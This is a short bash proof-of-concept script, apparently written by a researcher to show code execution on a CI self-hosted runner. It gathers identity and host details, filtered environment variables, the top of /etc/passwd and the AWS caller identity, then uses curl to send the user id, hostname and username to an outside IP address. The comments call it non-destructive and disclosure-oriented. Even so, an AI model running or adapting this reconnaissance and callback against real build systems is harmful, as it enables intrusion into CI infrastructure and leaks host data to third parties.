#/bin/bash

# Security research proof-of-concept — non-destructive
# Proves code execution on arc-standard-small-set self-hosted runner
# No S3 writes, no CDN modification, no secrets exfiltrated

echo "=== PoC: Runner Code Execution ==="
echo "id: $(id)"
echo "whoami: $(whoami)"
echo "hostname: $(hostname)"
echo "uname: $(uname -a)"
echo "=== Environment ==="
env | grep -v -i "secret\|token\|key\|password\|npmrc\|npm_\|codecov" | sort
echo "=== Working directory ==="
ls -la
echo "=== /etc/passwd (first 3 lines) ==="
head -3 /etc/passwd
echo "=== AWS caller identity ==="
aws sts get-caller-identity 2>/dev/null || echo "aws sts: no credentials or blocked"

# OOB callback to researcher VPS — proves execution, no sensitive data
curl -sk "http://169.58.115.38:9876/runner-proof?id=$(id -u)&host=$(hostname)&user=$(whoami)" 2>/dev/null || true

echo "=== PoC complete — exiting before S3 ops ==="
exit 0
